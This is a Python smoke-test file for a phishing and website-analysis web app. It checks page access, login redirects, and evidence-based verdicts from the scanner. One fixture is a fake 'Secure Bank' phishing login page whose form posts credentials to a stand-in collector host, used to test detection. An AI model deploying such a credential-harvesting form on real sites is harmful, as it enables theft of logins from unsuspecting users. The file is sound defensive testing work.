"""Every main page renders for a signed-in admin (200) and for an anonymous visitor redirects to login; the content page works end to end on a fixture."""
import os, sys, tempfile, unittest
from unittest import mock

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)
try:
    import _loss  # noqa: F401
except ImportError:
    try:
        import sklearn._loss._loss as _l
        sys.modules["_loss"] = _l
    except ImportError:
        pass
os.environ.setdefault("HYPER_NO_DB", "1")
from hyper import config, db, create_app  # noqa: E402
from werkzeug.security import generate_password_hash  # noqa: E402

PAGES = ["/dashboard", "/scan", "/content", "/visual", "/infra", "/intel", "/campaigns", "/graph", "/incidents", "/analyst", "/reports",
         "/settings", "/email", "/files", "/qr", "/hunt", "/lab", "/users"]

LOGIN = ("<html><head><title>Sign in to your account</title></head><body><h1>Secure Bank</h1><form action='https://collector.evil-host.top/p.php' method='post'>"
         "<input name=u placeholder=Email><input type=password name=p><button>Sign in</button></form><p>Verify your account now to avoid suspension</p></body></html>")
BLOG = ("<html lang=en><head><title>Garden notes</title><meta name=description content=plants><meta name=viewport content='width=device-width'></head><body>"
        "<nav><a href='/'>Home</a><a href='/about'>About</a></nav><h1>Tomatoes</h1>" + "<p>Growing tomatoes needs sun, water and patience. </p>" * 40 +
        "<a href='/privacy'>Privacy</a></body></html>")


class Smoke(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls._old = config.DB_PATH
        config.DB_PATH = os.path.join(tempfile.mkdtemp(), "smoke.db")
        db._READY.clear()
        cls.app = create_app(testing=False)
        db.execute("INSERT INTO users(username,full_name,pw_hash,role,created_at) VALUES(?,?,?,?,?)",
                   ("admin", "Admin", generate_password_hash("AdminPass123"), "admin", db.now()))
        cls.c = cls.app.test_client()
        cls.c.post("/login", data={"username": "admin", "password": "AdminPass123"})

    @classmethod
    def tearDownClass(cls):
        config.DB_PATH = cls._old
        db._READY.clear()

    def test_pages_render(self):
        bad = {p: self.c.get(p).status_code for p in PAGES}
        self.assertEqual({p: s for p, s in bad.items() if s != 200}, {})

    def test_anonymous_is_redirected(self):
        self.assertEqual(self.app.test_client().get("/content").status_code, 302)

    def _scan(self, html, host):
        from hyper.analysis import content
        url = f"https://{host}/"
        with mock.patch.object(content, "fetch", return_value=(url, 200, html, [url])):
            r = self.c.post("/content", data={"url": url}, follow_redirects=True)
        self.assertEqual(r.status_code, 200)
        return r.get_data(as_text=True)

    def test_content_page_end_to_end(self):
        body = self._scan(LOGIN, "secure-bank-verify.example")
        self.assertNotIn("التحليل الديناميكي", body)
        self.assertIn("يرسل كلمة المرور إلى موقع آخر", body)
        body2 = self._scan(BLOG, "garden-notes.example")
        self.assertIn("آمن", body2)

    def test_blocked_site_gets_an_evidence_based_assessment_not_a_fake_verdict(self):
        from hyper.analysis import content
        url = "https://blocked-shop.example/"
        blocked = "<html><body>Access denied. Your request has been blocked.</body></html>"
        with mock.patch.object(content, "fetch", return_value=(url, 403, blocked, [url])), mock.patch.object(content, "_wayback", return_value=None):
            body = self.c.post("/content", data={"url": url}, follow_redirects=True).get_data(as_text=True)
        self.assertIn("الأدلة التي بُني عليها الحكم", body)
        self.assertIn("رفض الوصول الآلي", body)
        self.assertIn("لم يُفحص / تعذّر", body)
        self.assertNotIn('class="badge v-Safe"', body)

    def _blocked_scan(self, host):
        from hyper.analysis import content
        url = f"https://{host}/"
        blocked = "<html><body>Access denied. Your request has been blocked.</body></html>"
        with mock.patch.object(content, "fetch", return_value=(url, 403, blocked, [{"url": url, "status": 403, "waf": "Cloudflare"}])), mock.patch.object(content, "_wayback", return_value=None):
            return self.c.post("/content", data={"url": url}, follow_redirects=True).get_data(as_text=True)

    def test_page_shows_families_confidence_and_what_was_not_examined(self):
        body = self._blocked_scan("www.facebook.com")
        for needle in ("ثقة ", "تغطية الأدلة", "عائلة الأدلة", "الوصول إلى الصفحة", "Cloudflare", "لا توجد قوائم مواقع موثوقة"):
            self.assertIn(needle, body)

    def test_fame_alone_is_never_safe(self):
        """In this offline sandbox no certificate / registration data can be fetched, so only the link is known: a famous name must not be Safe."""
        body = self._blocked_scan("www.facebook.com")
        hero = body[:body.index("الأدلة التي بُني عليها الحكم")]
        self.assertNotIn('class="badge v-Safe"', hero)
        self.assertNotIn('class="badge v-Dangerous"', hero)             # ... and refusing the scanner is not evidence of danger either


if __name__ == "__main__":
    unittest.main()
